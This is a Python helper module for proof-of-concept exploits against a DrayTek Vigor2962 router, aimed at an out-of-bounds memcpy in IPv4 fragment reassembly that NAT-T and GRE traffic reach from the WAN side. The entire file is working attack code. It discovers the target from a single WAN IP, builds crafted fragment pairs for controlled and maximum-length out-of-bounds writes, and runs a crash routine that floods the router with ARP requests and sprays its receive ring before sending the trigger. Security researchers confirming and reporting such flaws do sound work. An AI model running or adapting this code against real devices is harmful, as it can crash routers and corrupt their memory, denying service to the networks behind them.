#!/usr/bin/env python3
"""Shared helpers for the Vigor2962 MUSDK IPv4 fragment reassembly OOB PoCs.

Target: DrayTek Vigor2962 firmware 4.4.6.4, MUSDK/dray_dpdk user-space data plane.
The vulnerable operation is the destination-overflowing memcpy in
M_ipv4_do_reassembly (0x4a30b0, memcpy call site 0x4a31d0).

Two default-config WAN entry points reach the same rebuild function:
  * natt - IPv4 proto 17, UDP dst port 4500 (NAT-T; no IPsec SA required)
  * gre  - IPv4 proto 47 with GRE protocol 0x880b (PPTP GRE payload)

Quick start (WAN-only; no LAN traffic):
    python3 poc_natt_crash.py <TARGET_WAN_IP>

Only the target WAN IPv4 address is required. The WAN interface, source IPv4
address and target MAC are discovered automatically (route lookup, neighbour
table, ARP); use --iface/--src-ip/--src-mac/--dst-mac only to override them.
Crash grooming uses benign WAN ARP requests to the DUT WAN IP (its ARP replies
create in-flight WAN TX mbufs) plus WAN RX rotation; a LAN-side ping, if
available, is used only as a quick crash indicator. It is not authoritative:
the DUT monitor auto-restarts dray_dpdk and LAN management may return. For
authoritative crash confirmation use the Web admin UI Diagnostics >> Debug Logs
(see web_crash_log.py and README §3.1); no CLI/console channel is used.
"""

import argparse
import os
import random
import socket
import struct
import subprocess
import threading
import time

ENTRY_PROTO = {"natt": 17, "gre": 47}

# Buffer geometry observed on 4.4.6.4:
#   buffer base=head, data_off=208, mbuf data room=0x880=2176
#   first fragment IP header begins at head+208
#   OOB begins immediately after the 2176-byte data room.
DATA_OFF = 208
DATA_ROOM = 0x880
OOB_START = DATA_OFF + 20 + (DATA_ROOM - DATA_OFF - 20)  # 2176

# Placeholders used only when --print-only cannot detect the environment.
FALLBACK_IFACE = "eth0"
FALLBACK_SRC_IP = "192.0.2.1"
FALLBACK_DST_MAC = "02:00:00:00:00:02"
FALLBACK_SRC_MAC = "02:00:00:00:00:01"

# Exact geometry used by each trigger mode.  All offsets are relative to head.
GEOMETRY = {
    "precise": {
        "first_frame": 64,
        "T1": 1964,
        "second_offset": 1944,
        "dest_off": 2172,
        "oob_start": 2176,
        "max_controlled_oob": 1462,
        "note": "controlled OOB; L = N + 4; v5 = 130 + L; no uint16 wrap",
    },
    "maxlen": {
        "first_frame": 1500,
        "T1": 28,
        "second_total": 65535,
        "second_offset": 8,
        "dest_off": 236,
        "copy_end_off": 65751,
        "memcpy_len": 65515,
        "v5_wrapped": 1545,
        "controlled_oob": 0,
        "in_bounds_prefix": 1940,
        "note": "maximum 16-bit memcpy length; OOB content is source OOB read",
    },
    "maxctrl": {
        "first_frame": 1500,
        "T1": 1580,
        "second_total": 63995,
        "second_offset": 1560,
        "dest_off": 1788,
        "copy_end_off": 65763,
        "memcpy_len": 63975,
        "v5_wrapped": 5,
        "controlled_oob": 1078,
        "in_bounds_prefix": 388,
        "note": "maximum write reach; first 1078 OOB bytes controlled, rest source OOB read",
    },
    "large": {
        "first_frame": 1500,
        "T1": 1020,
        "second_total": 64555,
        "second_offset": 1000,
        "dest_off": 1228,
        "copy_end_off": 65763,
        "memcpy_len": 64535,
        "v5_wrapped": 565,
        "controlled_oob": 518,
        "in_bounds_prefix": 948,
        "note": "historical wrap geometry; maximum write reach",
    },
}




def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b"\0"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xffff) + (total >> 16)
    return (~total) & 0xffff


def mac_bytes(text: str) -> bytes:
    try:
        raw = bytes.fromhex(text.replace(":", "").replace("-", ""))
    except ValueError as exc:
        raise SystemExit(f"[-] Invalid MAC address: {text}") from exc
    if len(raw) != 6:
        raise SystemExit(f"[-] Invalid MAC address: {text}")
    return raw


def interface_mac(iface: str) -> str:
    path = f"/sys/class/net/{iface}/address"
    try:
        with open(path, "r", encoding="ascii") as f:
            return f.read().strip()
    except OSError as exc:
        raise SystemExit(f"[-] Cannot read source MAC for {iface}: {exc}; pass --src-mac") from exc


def _ip_command(args):
    """Run `ip -o ...`, falling back to `ip ...`; return stdout or None."""
    for prefix in (["ip", "-o"], ["ip"]):
        try:
            out = subprocess.check_output(prefix + args, stderr=subprocess.DEVNULL,
                                          text=True, timeout=3)
            return out
        except Exception:
            continue
    return None


def route_lookup(dst_ip: str):
    """Return (dev, src_ip) for dst_ip from the local routing table."""
    out = _ip_command(["route", "get", dst_ip])
    if not out:
        return None, None
    tokens = out.split()
    dev = src = None
    for i, tok in enumerate(tokens[:-1]):
        if tok == "dev":
            dev = tokens[i + 1]
        elif tok == "src":
            src = tokens[i + 1]
    return dev, src


def neighbor_lookup(dst_ip: str, iface: str):
    """Return target MAC from the local neighbour table, if present."""
    out = _ip_command(["neigh", "show"])
    if not out:
        return None
    for line in out.splitlines():
        parts = line.split()
        if not parts or parts[0] != dst_ip:
            continue
        if "dev" in parts and "lladdr" in parts:
            try:
                if parts[parts.index("dev") + 1] != iface:
                    continue
            except IndexError:
                pass
            try:
                return parts[parts.index("lladdr") + 1]
            except IndexError:
                pass
    return None


def arp_resolve(iface: str, dst_ip: str, src_mac: str, src_ip: str, timeout: float = 2.0):
    """Send an ARP request on iface and return the target's MAC, or None."""
    probe = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    try:
        probe.bind((iface, 0))
        probe.settimeout(0.25)
        arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 1,
                          mac_bytes(src_mac), socket.inet_aton(src_ip),
                          b"\0" * 6, socket.inet_aton(dst_ip))
        frame = b"\xff" * 6 + mac_bytes(src_mac) + b"\x08\x06" + arp
        probe.send(frame)
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                reply, _ = probe.recvfrom(2048)
            except socket.timeout:
                continue
            if len(reply) < 42 or reply[12:14] != b"\x08\x06":
                continue
            htype, ptype, hlen, plen, oper = struct.unpack("!HHBBH", reply[14:22])
            if htype != 1 or ptype != 0x0800 or oper != 2:
                continue
            sender_mac = reply[22:28]
            sender_ip = reply[28:32]
            if sender_ip == socket.inet_aton(dst_ip):
                return ":".join(f"{b:02x}" for b in sender_mac)
    finally:
        probe.close()
    return None


def derive_spray_ip(src_ip: str, dst_ip: str) -> str:
    """Pick a same-subnet source IPv4 for benign RX-rotation frames."""
    parts = src_ip.split(".")
    if len(parts) != 4:
        return src_ip
    try:
        last = int(parts[3])
        base = ".".join(parts[:3])
    except ValueError:
        return src_ip
    for delta in (58, 68, 78, 88, 98, 108, 118, 128, 138, 148, 158, 168, 178, 188, 198, 208, 218, 228, 238):
        cand = f"{base}.{((last + delta - 1) % 254) + 1}"
        if cand not in (src_ip, dst_ip):
            return cand
    return src_ip


def resolve_target(args, need_arp: bool) -> None:
    """Populate iface/src IP/MAC/target MAC from a single target WAN IP."""
    try:
        socket.inet_aton(args.target_ip)
    except OSError as exc:
        raise SystemExit(f"[-] Invalid target WAN IPv4 address: {args.target_ip}") from exc

    route_dev = route_src = None
    if not args.iface or not args.src_ip:
        route_dev, route_src = route_lookup(args.target_ip)

    iface = args.iface or route_dev
    src_ip = args.src_ip or route_src
    placeholder = False
    if not iface:
        if args.print_only:
            iface = FALLBACK_IFACE
            placeholder = True
        else:
            raise SystemExit("[-] Cannot determine WAN interface from route; pass --iface")
    if not src_ip:
        if args.print_only:
            src_ip = FALLBACK_SRC_IP
            placeholder = True
        else:
            raise SystemExit("[-] Cannot determine source IPv4 from route; pass --src-ip")

    if not os.path.exists(f"/sys/class/net/{iface}"):
        if args.print_only:
            placeholder = True
        else:
            raise SystemExit(f"[-] Interface {iface} not found; pass --iface")

    src_mac = args.src_mac
    if not src_mac:
        try:
            src_mac = interface_mac(iface)
        except SystemExit:
            if args.print_only:
                src_mac = FALLBACK_SRC_MAC
                placeholder = True
            else:
                raise

    dst_mac = args.dst_mac
    if not dst_mac:
        dst_mac = neighbor_lookup(args.target_ip, iface)
    if not dst_mac and need_arp and not placeholder:
        print(f"[*] Resolving {args.target_ip} MAC via ARP on {iface} ...", flush=True)
        dst_mac = arp_resolve(iface, args.target_ip, src_mac, src_ip)
    if not dst_mac:
        if args.print_only:
            dst_mac = FALLBACK_DST_MAC
            placeholder = True
        else:
            raise SystemExit("[-] Could not resolve target WAN MAC; check L2 connectivity or pass --dst-mac")

    for value in (src_mac, dst_mac):
        mac_bytes(value)
    args.iface = iface
    args.src_ip = src_ip
    args.src_mac = src_mac
    args.dst_mac = dst_mac
    args.placeholder = placeholder
    suffix = " (placeholder values for --print-only)" if placeholder else ""
    print(f"[*] target={args.target_ip} iface={iface} src={src_ip} dst_mac={dst_mac}{suffix}", flush=True)


def build_ipv4(total: int, ident: int, frag: int, proto: int, payload: bytes,
               src_ip: str, dst_ip: str) -> bytes:
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, ident, frag, 64, proto, 0,
                      socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    hdr = hdr[:10] + struct.pack("!H", checksum(hdr)) + hdr[12:]
    return hdr + payload


def ethernet(dst_mac: bytes, src_mac: bytes, payload: bytes) -> bytes:
    return dst_mac + src_mac + b"\x08\x00" + payload


def build_fragments(entry: str, mode: str, args, marker: str, ident: int):
    """Build the two IPv4 fragments for one trigger datagram."""
    if entry not in ENTRY_PROTO:
        raise ValueError(f"unknown entry {entry}")
    if mode not in GEOMETRY:
        raise ValueError(f"unknown mode {mode}")
    g = GEOMETRY[mode]
    proto = ENTRY_PROTO[entry]
    dmac, smac = mac_bytes(args.dst_mac), mac_bytes(args.src_mac)
    payload_len = 1500 - 14 - 20

    if mode == "precise":
        first_frame = g["first_frame"]
        first_payload_len = first_frame - 14 - 20
        T1 = g["T1"]
        first_end = T1 - 20
        n = args.oob_len
        if not 1 <= n <= g["max_controlled_oob"]:
            raise ValueError(f"oob-len must be 1..{g['max_controlled_oob']} for precise mode")
        L = 4 + n
        if 20 + L > 1500:
            raise ValueError("second fragment exceeds 1500-byte Ethernet frame")
        marker_b = marker.encode()
        if len(marker_b) > n:
            raise ValueError("marker is longer than --oob-len")
        oob = marker_b + b"E" * (n - len(marker_b))
        second_payload = b"PAD!" + oob
        second_total = 20 + L
        v5 = (DATA_OFF + (first_frame - 14) + L - 128) & 0xffff
        if v5 > 0x800:
            raise ValueError(f"v5={v5} would be rejected (must be <= 0x800)")
        if first_end + L > 0xffff:
            raise ValueError("second fragment end wraps uint16")
        dest_off = DATA_OFF + 20 + first_end
        controlled_oob = n
        frame1_payload_len = first_payload_len
    else:
        first_frame = g["first_frame"]
        frame1_payload_len = payload_len
        T1 = g["T1"]
        first_end = T1 - 20
        L = g["second_total"] - 20
        second_total = g["second_total"]
        if g["second_offset"] != first_end:
            raise ValueError("internal geometry error: offset != first_end")
        if first_end + L != (g["second_offset"] + L) & 0xffff:
            raise ValueError("internal geometry error: collector completion mismatch")
        if first_end + L > 0xffff:
            raise ValueError("collector end would wrap uint16")
        v5 = (DATA_OFF + (first_frame - 14) + L - 128) & 0xffff
        if v5 > 0x800:
            raise ValueError(f"v5={v5} would be rejected (must be <= 0x800)")
        dest_off = DATA_OFF + T1
        copy_end = dest_off + L
        if copy_end != g["copy_end_off"]:
            raise ValueError("internal geometry error: copy end mismatch")
        marker_b = marker.encode()
        src_oob_off = g["in_bounds_prefix"]
        if mode == "maxlen":
            # All OOB bytes come from the source OOB read; keep actual payload nonzero.
            second_payload = b"C" * payload_len
        else:
            if marker_b and len(marker_b) > payload_len - src_oob_off:
                raise ValueError("marker does not fit in the controlled OOB area")
            second_payload = (b"C" * src_oob_off + marker_b +
                              b"D" * (payload_len - src_oob_off - len(marker_b)))
        controlled_oob = max(0, payload_len - src_oob_off)
        if controlled_oob != g["controlled_oob"]:
            raise ValueError("internal geometry error: controlled OOB mismatch")

    # First fragment payload: NAT-T UDP/4500 header or GRE header 0x880b.
    if entry == "natt":
        if mode == "precise":
            udp_len = frame1_payload_len
        else:
            udp_len = T1 - 20
        if frame1_payload_len < 8:
            raise ValueError("first fragment too short for UDP header")
        first_payload = struct.pack("!HHHH", 4500, 4500, udp_len, 0) + b"A" * (frame1_payload_len - 8)
    else:
        if frame1_payload_len < 4:
            raise ValueError("first fragment too short for GRE header")
        first_payload = b"\x20\x01\x88\x0b" + b"A" * (frame1_payload_len - 4)

    f1 = ethernet(dmac, smac, build_ipv4(T1, ident, 0x2000, proto, first_payload,
                                         args.src_ip, args.target_ip))
    f2 = ethernet(dmac, smac, build_ipv4(second_total, ident, first_end // 8, proto,
                                         second_payload, args.src_ip, args.target_ip))
    if len(f1) > 1514 or len(f2) > 1514:
        raise ValueError("fragment frame exceeds Ethernet MTU")

    info = {
        "entry": entry,
        "mode": mode,
        "T1": T1,
        "T2": second_total,
        "offset": first_end,
        "memcpy_len": L,
        "dest_off": dest_off,
        "oob_start": g.get("oob_start", OOB_START),
        "copy_end_off": dest_off + L,
        "v5_wrapped": v5,
        "controlled_oob": controlled_oob,
        "first_frame": len(f1),
        "second_frame": len(f2),
        "marker": marker,
    }
    return f1, f2, info


def print_geometry(info):
    print(f"[+] entry={info['entry']} mode={info['mode']} "
          f"T1={info['T1']} T2={info['T2']} offset={info['offset']} "
          f"memcpy_len={info['memcpy_len']} v5_wrapped={info['v5_wrapped']}")
    print(f"[+] dest=head+{info['dest_off']} OOB_start=head+{info['oob_start']} "
          f"copy_end=head+{info['copy_end_off']} controlled_oob={info['controlled_oob']}")
    print(f"[+] marker={info['marker']!r} first_frame={info['first_frame']} "
          f"second_frame={info['second_frame']}")


def add_frame_args(p):
    p.add_argument("target_ip", metavar="TARGET_WAN_IP",
                   help="target WAN IPv4 address (for example 192.0.2.10)")
    p.add_argument("--iface", default=None,
                   help="WAN-side raw Ethernet interface; auto-detected from route if omitted")
    p.add_argument("--src-ip", default=None,
                   help="source IPv4 address; auto-detected from route if omitted")
    p.add_argument("--src-mac", default=None,
                   help="source MAC; defaults to the interface MAC")
    p.add_argument("--dst-mac", default=None,
                   help="target WAN MAC; auto-resolved via neighbour/ARP if omitted")
    p.add_argument("--ident", type=lambda x: int(x, 0), default=None,
                   help="IPv4 identification (default: random)")
    p.add_argument("--print-only", action="store_true",
                   help="print geometry/plan without sending anything")
    return p


def identity(args):
    if args.ident is not None:
        return args.ident & 0xffff
    return random.getrandbits(16) | 1


def send_pair(iface: str, f1: bytes, f2: bytes, gap: float = 0.001):
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
    sock.bind((iface, 0))
    sock.send(f1)
    if gap:
        time.sleep(gap)
    sock.send(f2)
    sock.close()


def run_precise(entry: str):
    parser = argparse.ArgumentParser(
        description=f"Vigor2962 MUSDK {entry.upper()} entry: controlled precise OOB write")
    add_frame_args(parser)
    parser.add_argument("--oob-len", type=int, default=1462,
                        help="fully controlled OOB bytes, 1..1462 (default: 1462)")
    parser.add_argument("--marker", default=f"{entry.upper()}_OOB_START!")
    args = parser.parse_args()
    resolve_target(args, need_arp=not args.print_only)
    ident = identity(args)
    f1, f2, info = build_fragments(entry, "precise", args, args.marker, ident)
    print("[*] One IPv4 datagram, two fragments; controlled precise OOB geometry:")
    print_geometry(info)
    if args.print_only:
        print("[*] --print-only: nothing sent")
        return
    send_pair(args.iface, f1, f2)
    print("[+] Sent one controlled-precise OOB datagram")
    print("[*] Use GDB at 0x4a31d0 to observe dest/src/len; OOB starts at head+2176")


def run_max(entry: str):
    parser = argparse.ArgumentParser(
        description=f"Vigor2962 MUSDK {entry.upper()} entry: maximum uint16-wrap OOB write")
    add_frame_args(parser)
    parser.add_argument("--mode", choices=["maxlen", "maxctrl", "large"], default="maxctrl",
                        help="maxlen: L=65515; maxctrl: max write reach; large: historical wrap")
    parser.add_argument("--marker", default=f"{entry.upper()}_MAX_OOB!")
    args = parser.parse_args()
    resolve_target(args, need_arp=not args.print_only)
    ident = identity(args)
    f1, f2, info = build_fragments(entry, args.mode, args, args.marker, ident)
    print("[*] One IPv4 datagram, two fragments; uint16-wrap OOB geometry:")
    print_geometry(info)
    if args.print_only:
        print("[*] --print-only: nothing sent")
        return
    send_pair(args.iface, f1, f2)
    print("[+] Sent one uint16-wrap OOB datagram")
    print("[*] A single idle datagram may only cause a transient WAN DoS; "
          "use poc_natt_crash.py / poc_gre_crash.py for the single-datagram crash.")


def _netns_list():
    try:
        return subprocess.check_output(["ip", "netns", "list"], text=True,
                                       stderr=subprocess.DEVNULL, timeout=3)
    except Exception:
        return None


def _netns_default_gw(netns: str):
    """Return the default gateway inside a netns, or None."""
    try:
        out = subprocess.check_output(
            ["ip", "netns", "exec", netns, "ip", "route", "show", "default"],
            text=True, stderr=subprocess.DEVNULL, timeout=3)
    except Exception:
        return None
    for line in out.splitlines():
        parts = line.split()
        if "via" in parts:
            try:
                return parts[parts.index("via") + 1]
            except IndexError:
                pass
    return None


def ping_lan(netns: str, gw: str, timeout: int = 1) -> bool:
    """ICMP ping from inside the LAN netns to the DUT LAN gateway."""
    try:
        res = subprocess.run(
            ["ip", "netns", "exec", netns, "ping", "-c", "1", "-W", str(timeout), gw],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=timeout + 3)
        return res.returncode == 0
    except Exception:
        return False


def _find_lan_observer(preferred: str = None):
    """Return a netns usable as a quick LAN ping observer (auto if unambiguous)."""
    nets = _netns_list()
    if not nets:
        return None
    names = [line.split()[0] for line in nets.splitlines() if line.strip()]
    if preferred:
        return preferred if preferred in names else None
    if len(names) == 1:
        return names[0]
    return None


def build_arp_request(smac: bytes, src_ip: str, dst_ip: str) -> bytes:
    """Normal ARP request for the DUT WAN IP; its reply is WAN TX traffic."""
    arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 1, smac,
                      socket.inet_aton(src_ip), b"\0" * 6,
                      socket.inet_aton(dst_ip))
    frame = b"\xff" * 6 + smac + b"\x08\x06" + arp
    return frame + b"\0" * max(0, 60 - len(frame))


def wan_arp_load(iface: str, smac: bytes, src_ip: str, dst_ip: str,
                 rate: int, duration: float, stop: threading.Event, stats: dict):
    """Send benign WAN ARP requests at ~rate pps to keep WAN TX mbufs active."""
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
    sock.bind((iface, 0))
    frame = build_arp_request(smac, src_ip, dst_ip)
    batch = max(1, rate // 100)
    t0 = time.time()
    while not stop.is_set() and time.time() - t0 < duration:
        for _ in range(batch):
            try:
                sock.send(frame)
            except OSError:
                pass
        stats["sent"] += batch
        time.sleep(0.01)
    sock.close()


def run_crash(entry: str):
    parser = argparse.ArgumentParser(
        description=f"Vigor2962 MUSDK {entry.upper()} entry: WAN-only, single-script, "
                    f"single-OOB-datagram dray_dpdk crash")
    add_frame_args(parser)
    parser.add_argument("--mode", choices=["maxctrl", "maxlen", "large"], default="maxctrl",
                        help="OOB trigger geometry (default: maxctrl, maximum write reach)")
    parser.add_argument("--marker", default=None)
    parser.add_argument("--wan-load", choices=["arp", "none"], default="arp",
                        help="WAN-side normal traffic load for in-flight TX mbufs (default: arp)")
    parser.add_argument("--wan-rate", type=int, default=20000,
                        help="ARP requests per second for the WAN load (default: 20000)")
    parser.add_argument("--wan-duration", type=float, default=2.5,
                        help="WAN load duration in seconds (default: 2.5)")
    parser.add_argument("--rx-spray", type=int, default=3000,
                        help="benign WAN RX UDP frames used to rotate the RX ring")
    parser.add_argument("--spray-src-ip", default=None,
                        help="source IPv4 for benign RX rotation (default: derived from source IP)")
    parser.add_argument("--pre-delay", type=float, default=0.5)
    parser.add_argument("--after-spray-delay", type=float, default=0.15)
    parser.add_argument("--post-delay", type=float, default=1.5)
    parser.add_argument("--lan-ping-netns", default=None,
                        help="optional local netns used only as a quick LAN ping observer")
    parser.add_argument("--lan-gw", default=None,
                        help="optional DUT LAN IP for observer ping (default: from observer route)")
    parser.add_argument("--no-lan-ping", action="store_true",
                        help="disable the optional LAN ping observer check")
    parser.add_argument("--lan-probe-count", type=int, default=3,
                        help="quick LAN observer pings after trigger (default: 3)")
    parser.add_argument("--lan-probe-interval", type=float, default=0.5,
                        help="seconds between post-trigger LAN pings (default: 0.5)")
    args = parser.parse_args()
    if args.marker is None:
        args.marker = f"MAX_{entry.upper()}_OOB!"

    resolve_target(args, need_arp=not args.print_only)
    if args.spray_src_ip is None:
        args.spray_src_ip = derive_spray_ip(args.src_ip, args.target_ip)
    ident = identity(args)
    f1, f2, info = build_fragments(entry, args.mode, args, args.marker, ident)

    print("[*] WAN-only crash plan:")
    print_geometry(info)
    if args.wan_load == "arp":
        print(f"[*] WAN load: benign ARP requests at ~{args.wan_rate} pps for "
              f"{args.wan_duration}s; DUT ARP replies create in-flight WAN TX mbufs")
    else:
        print("[*] WAN load: disabled (--wan-load none)")
    print(f"[*] WAN RX rotation: {args.rx_spray} benign frames from {args.spray_src_ip}; "
          f"trigger: ONE {entry.upper()} {args.mode} OOB datagram")
    print("[*] No LAN traffic is generated; LAN ping, if any, is only a quick "
          "indicator (verify via Web Debug Logs).")
    if args.print_only:
        print("[*] --print-only: nothing sent, no WAN load started")
        return

    observer = None
    observer_gw = None
    if not args.no_lan_ping:
        observer = _find_lan_observer(args.lan_ping_netns)
        if observer:
            observer_gw = args.lan_gw or _netns_default_gw(observer)
            if observer_gw and ping_lan(observer, observer_gw):
                print(f"[*] LAN observer baseline OK: {observer_gw} replies from {observer} "
                      f"(quick indicator only; no LAN load)")
            else:
                print(f"[*] LAN observer {observer} unusable; skipping automatic ping check")
                observer = None
        else:
            print("[*] No LAN observer netns found; confirm via Web Debug Logs "
                  "(Diagnostics >> Debug Logs) and/or an independent LAN ping")
    else:
        print("[*] LAN observer disabled (--no-lan-ping)")

    load_stop = threading.Event()
    load_stats = {"sent": 0}
    loader = None
    if args.wan_load == "arp":
        loader = threading.Thread(target=wan_arp_load,
                                  args=(args.iface, mac_bytes(args.src_mac), args.src_ip,
                                        args.target_ip, args.wan_rate, args.wan_duration,
                                        load_stop, load_stats),
                                  daemon=True)
        loader.start()
    time.sleep(args.pre_delay)

    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
    sock.bind((args.iface, 0))
    # A) Rotate the WAN RX ring with benign UDP frames (payload 'Q'), no OOB.
    dmac, smac = mac_bytes(args.dst_mac), mac_bytes(args.src_mac)
    q_payload = b"Q" * 1400
    for i in range(args.rx_spray):
        udp_len = 8 + len(q_payload)
        udp = struct.pack("!HHHH", 40000 + (i % 20000), 40001, udp_len, 0) + q_payload
        frame = ethernet(dmac, smac,
                         build_ipv4(20 + udp_len, 0x6000 + (i & 0xfff), 0, 17,
                                    udp, args.spray_src_ip, args.target_ip))
        try:
            sock.send(frame)
        except OSError:
            pass
    print(f"[+] WAN RX ring rotation: {args.rx_spray} benign UDP frames sent (payload 'Q')")
    time.sleep(args.after_spray_delay)
    # B) Send exactly ONE OOB datagram (two fragments).
    sock.send(f1)
    time.sleep(0.001)
    sock.send(f2)
    sock.close()
    print(f"[+] Sent ONE OOB datagram mode={args.mode} ident=0x{ident:04x}")
    time.sleep(args.post_delay)
    load_stop.set()
    if loader is not None:
        loader.join(timeout=2)
        print(f"[+] WAN ARP load sent: {load_stats['sent']} requests")
    crash_indicator = None
    if observer:
        probes = max(1, args.lan_probe_count)
        replies = 0
        for i in range(probes):
            if ping_lan(observer, observer_gw):
                replies += 1
            if i + 1 < probes:
                time.sleep(args.lan_probe_interval)
        print(f"[*] LAN observer probes after trigger: {replies}/{probes} replies")
        if replies == 0:
            crash_indicator = True
            print(f"[+] CRASH INDICATOR (quick): LAN ping {observer_gw} stopped replying "
                  f"after trigger ({replies}/{probes} probes). The monitor may restart "
                  f"dray_dpdk and LAN may return; confirm via Web Diagnostics >> Debug Logs "
                  f"or a core. Power-cycle only if management stays down.")
        elif replies == probes:
            crash_indicator = False
            print(f"[-] NO CRASH INDICATOR: LAN ping {observer_gw} still replies after trigger; "
                  f"this attempt may have missed or the DUT may have auto-restarted before "
                  f"the probes. Confirm via Web Debug Logs if exact status is needed.")
        else:
            print(f"[!] LAN observer intermittent ({replies}/{probes} replies); a crash/restart "
                  f"is possible. Wait, then confirm via Web Debug Logs; do not rely on ping.")
    else:
        print("[*] Automatic LAN ping unavailable; LAN ping is only a quick indicator. "
              "Confirm via Web Debug Logs (admin) and/or a core; WAN80 may stay up.")
    if crash_indicator:
        print("[+] Done: LAN loss observed; verify crash via Web Debug Logs "
              "(Process Die / core).")
    elif crash_indicator is False:
        print("[+] Done: no LAN loss observed in these probes; check Web Debug Logs "
              "and retry if there is no new Process Die.")
    else:
        print("[+] Done: WAN-only trigger sent; confirm via Web Debug Logs and/or an "
              "independent LAN ping.")


__all__ = ["build_fragments", "run_precise", "run_max", "run_crash"]
